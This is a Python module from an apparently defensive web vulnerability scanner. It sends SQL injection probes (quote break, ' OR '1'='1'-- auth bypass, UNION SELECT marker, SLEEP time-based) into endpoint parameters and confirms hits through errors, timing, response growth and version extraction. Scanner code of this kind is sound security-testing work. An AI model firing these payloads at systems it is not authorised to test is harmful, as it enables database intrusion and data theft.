"""Active SQL injection probes with proof in response."""

from collections.abc import Awaitable, Callable
from typing import Any

from app.fuzzers.baseline import compute_baseline, detect_anomalies
from app.fuzzers.engine import FuzzEngine
from app.fuzzers.injection_targets import expand_injection_targets
from app.scanners.http_client import ScopedHttpClient
from app.scanners.types import ScanFinding

SQL_ERROR_MARKERS = (
    "sql syntax",
    "mysql",
    "postgresql",
    "sqlite",
    "ora-",
    "odbc",
    "unclosed quotation",
    "quoted string not properly terminated",
)

class _BuiltinSqliProbes:
    safe = [
        ("'", "quote break"),
        ("' OR '1'='1'--", "auth bypass"),
        ("1 AND 1=2 UNION SELECT 'WEBAUDIT_SQLI'--", "union marker"),
    ]
    full = safe + [
        ("1' AND SLEEP(3)--", "time-based"),
        ("' UNION SELECT NULL,NULL--", "union null"),
    ]


BUILTIN_SQLI_PROBES = _BuiltinSqliProbes()

PROBES_SAFE = BUILTIN_SQLI_PROBES.safe
PROBES_FULL = BUILTIN_SQLI_PROBES.full


OnScanProgress = Callable[[str, str, dict[str, Any]], Awaitable[None]]


async def attack_sqli(
    http: ScopedHttpClient,
    endpoints: list,
    *,
    safe_mode: bool = True,
    on_progress: OnScanProgress | None = None,
    stop_check: Callable[[], bool] | None = None,
) -> list[ScanFinding]:
    findings: list[ScanFinding] = []
    from app.payloads.wordlist_loader import load_active_sqli_probes

    # Prefer error/union builtins first (labs like DVWA), then a short wordlist slice.
    probe_cap = 12 if safe_mode else 24
    builtins = list(BUILTIN_SQLI_PROBES.safe if safe_mode else BUILTIN_SQLI_PROBES.full)
    wl = load_active_sqli_probes(safe_mode=safe_mode, limit=probe_cap)
    seen: set[str] = set()
    probes: list[tuple[str, str]] = []
    for payload, label in [*builtins, *wl]:
        if payload in seen:
            continue
        seen.add(payload)
        probes.append((payload, label))
        if len(probes) >= probe_cap + len(builtins):
            break
    tested = 0
    max_tests = 80 if not safe_mode else 50
    targets = expand_injection_targets(endpoints)

    def _target_priority(t: Any) -> tuple[int, str]:
        url_l = (getattr(t, "url", "") or "").lower()
        keys = " ".join(str(k).lower() for k in (getattr(t, "parameters", None) or {}))
        score = 0
        for hint in ("sqli", "sql", "xss", "inject", "search", "id", "user", "query", "q"):
            if hint in url_l or hint in keys:
                score -= 10
        # Deprioritize upload/exec noise
        for noise in ("upload", "captcha", "security.php"):
            if noise in url_l:
                score += 20
        return (score, url_l)

    ordered = sorted(targets, key=_target_priority)[:40]

    for target in ordered:
        if tested >= max_tests or (stop_check and stop_check()):
            break
        params = dict(target.parameters)
        ep_url = target.url
        ep_method = target.method

        for param_name in list(params.keys())[:4]:
            if tested >= max_tests or (stop_check and stop_check()):
                break
            from app.fuzzers.param_priority import should_skip_param

            pname = str(param_name).lower()
            if should_skip_param(pname):
                continue
            # Username only on login/sqli surfaces — setup/csrf noise otherwise.
            if pname in {"username", "user", "login"} and not any(
                h in ep_url.lower() for h in ("login", "sqli", "signin", "auth")
            ):
                continue
            baseline_params = dict(params)
            try:
                if ep_method == "GET":
                    base_resp = await http.get(FuzzEngine._build_url(ep_url, baseline_params))
                else:
                    base_resp = await http.post(ep_url, data=baseline_params)
                tx = http.transactions[-1]
                baseline = compute_baseline(base_resp, tx.get("timing_ms", 0))
            except Exception:
                continue

            for payload, label in probes:
                if stop_check and stop_check():
                    return findings
                tested += 1
                if tested > max_tests:
                    return findings
                if on_progress:
                    await on_progress(
                        "sqli",
                        f"SQLi probe «{label}» → `{param_name}` @ {ep_url[:80]}",
                        {
                            "reasoning": f"Payload: {payload[:80]}",
                            "parameter": param_name,
                            "probe": label,
                            "url": ep_url,
                            "method": ep_method,
                        },
                    )
                test_params = dict(params)
                test_params[param_name] = payload
                try:
                    if ep_method == "GET":
                        resp = await http.get(FuzzEngine._build_url(ep_url, test_params))
                    else:
                        resp = await http.post(ep_url, data=test_params)
                    tx = http.transactions[-1]
                    timing = tx.get("timing_ms", 0)
                except Exception:
                    continue

                body = resp.text or ""
                body_l = body.lower()
                proof_parts: list[str] = []
                confirmed = False

                needs_verify = False
                if "WEBAUDIT_SQLI" in body:
                    # True UNION leak: marker appears without echoing the full SQL payload.
                    echoed = payload in body or payload.replace("'", "") in body
                    if echoed and not any(m in body_l for m in SQL_ERROR_MARKERS):
                        proof_parts.append(
                            "UNION marker present but full payload also echoed — likely reflection, needs_verify"
                        )
                        needs_verify = True
                    else:
                        proof_parts.append("UNION marker WEBAUDIT_SQLI in response without full payload echo")
                        confirmed = True
                if any(m in body_l for m in SQL_ERROR_MARKERS):
                    proof_parts.append("SQL error string in response body")
                    confirmed = True
                if payload.startswith("1' AND SLEEP") and timing > baseline.timing_ms * 2.5 + 2500:
                    proof_parts.append(f"Time delay {timing:.0f}ms vs baseline {baseline.timing_ms:.0f}ms")
                    confirmed = True
                # Boolean / OR-true dumps (DVWA low): body grows or repeats row markers.
                row_markers = body_l.count("first name") + body_l.count("surname")
                base_sample = (getattr(baseline, "body_sample", None) or "").lower()
                baseline_rows = base_sample.count("first name") + base_sample.count("surname")
                grew = (
                    resp.status_code == 200
                    and baseline.status_code in (200, 401, 403)
                    and len(body) > max(baseline.content_length * 1.25, baseline.content_length + 80)
                )
                multi_row = row_markers >= 4 and row_markers > baseline_rows + 2
                if grew or multi_row:
                    proof_parts.append(
                        "Response grew vs baseline / multiple SQL row markers (boolean/OR injection)"
                    )
                    confirmed = True

                anomalies = detect_anomalies(baseline, resp, timing, payload)
                if not confirmed and any(a["type"] == "sql_error" for a in anomalies):
                    confirmed = True
                    proof_parts.append("Fuzz anomaly: sql_error")

                if confirmed or needs_verify:
                    tested += 1
                    is_confirmed = bool(confirmed)
                    proof_exploit = None
                    proof_payload = payload
                    # Invicti-lite: after signal, try safe version extraction (no table dumps).
                    if is_confirmed:
                        from app.knowledge.proof_exploit import (
                            SQLI_VERSION_PROBES,
                            attach_proof_fields,
                            extract_sql_version_proof,
                        )

                        proof_exploit = extract_sql_version_proof(body)
                        if not proof_exploit:
                            for vp, vl in SQLI_VERSION_PROBES[:4]:
                                if stop_check and stop_check():
                                    break
                                tested += 1
                                vparams = dict(params)
                                vparams[param_name] = vp
                                try:
                                    if ep_method == "GET":
                                        vresp = await http.get(
                                            FuzzEngine._build_url(ep_url, vparams)
                                        )
                                    else:
                                        vresp = await http.post(ep_url, data=vparams)
                                except Exception:
                                    continue
                                vbody = vresp.text or ""
                                proof_exploit = extract_sql_version_proof(vbody)
                                if proof_exploit:
                                    proof_parts.append(f"version probe «{vl}» succeeded")
                                    proof_payload = vp
                                    body = vbody
                                    break
                        ev = {
                            "attack_type": "sqli_active",
                            "url": ep_url,
                            "method": ep_method,
                            "parameter": param_name,
                            "payload": proof_payload,
                            "probe": label,
                            "status": resp.status_code,
                            "timing_ms": timing,
                            "proof": "; ".join(proof_parts),
                            "response_preview": body[:400],
                            "confirmed": is_confirmed,
                            "needs_verify": needs_verify and not is_confirmed,
                        }
                        if proof_exploit:
                            ev = attach_proof_fields(ev, proof_of_exploit=proof_exploit)
                    else:
                        ev = {
                            "attack_type": "sqli_active",
                            "url": ep_url,
                            "method": ep_method,
                            "parameter": param_name,
                            "payload": payload,
                            "probe": label,
                            "status": resp.status_code,
                            "timing_ms": timing,
                            "proof": "; ".join(proof_parts),
                            "response_preview": body[:400],
                            "confirmed": is_confirmed,
                            "needs_verify": needs_verify and not is_confirmed,
                        }
                    title = (
                        f"SQL injection confirmed ({label}) in {param_name}"
                        if is_confirmed
                        else f"Possible SQLi ({label}) in {param_name} — needs verify"
                    )
                    findings.append(
                        ScanFinding(
                            title=title,
                            category="sqli",
                            severity="critical" if is_confirmed else "medium",
                            description=(
                                f"Active probe '{label}' on parameter '{param_name}' at {ep_url} "
                                + (
                                    "produced verifiable SQLi indicators."
                                    if is_confirmed
                                    else "showed a weak UNION/reflection signal — confirm manually before escalating."
                                )
                                + (f" Proof: {proof_exploit}" if proof_exploit else "")
                            ),
                            evidence=ev,
                            reproduction_steps=[
                                f"{ep_method} {ep_url}",
                                f"Set {param_name}={proof_payload}",
                            ],
                            confirmed=is_confirmed,
                        )
                    )
                    break

    return findings
